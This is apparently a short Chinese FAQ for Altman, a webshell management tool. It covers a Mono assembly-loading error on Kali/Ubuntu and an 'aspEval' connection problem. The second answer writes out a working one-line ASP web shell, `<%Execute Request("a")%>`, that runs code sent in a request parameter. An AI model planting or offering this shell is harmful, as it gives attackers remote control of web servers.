1. Q: 在kali\ubuntu下运行程序的时候报如下错误：

  ``` C#
Unhandled Exception:
System.IO.FileNotFoundException: Could not load file or assembly 'Altman, Version=3.0.0.37363, Culture=neutral, PublicKeyToken=null' or one of its dependencies.
File name: 'Altman, Version=3.0.0.37363, Culture=neutral, PublicKeyToken=null'
[ERROR] FATAL UNHANDLED EXCEPTION: System.IO.FileNotFoundException: Could not load file or assembly 'Altman, Version=3.0.0.37363, Culture=neutral, PublicKeyToken=null' or one of its dependencies.
File name: 'Altman, Version=3.0.0.37363, Culture=neutral, PublicKeyToken=null'
  ```
  A: 这似乎是mono的一个bug，原因是找不到指定目录下的dll文件。将Bin目录下的`Altman.*.dll`和`Eto.*.dll`剪切到程序根目录就ok了。

2. Q: Altman连接aspEval类型，无法连接？

   A: 是之前脚本类型错误的命名导致的。实际上aspEval对应的一句话服务端代码为`<%Execute Request("a")%>`而不是eval，修改一下服务端代码就可以了。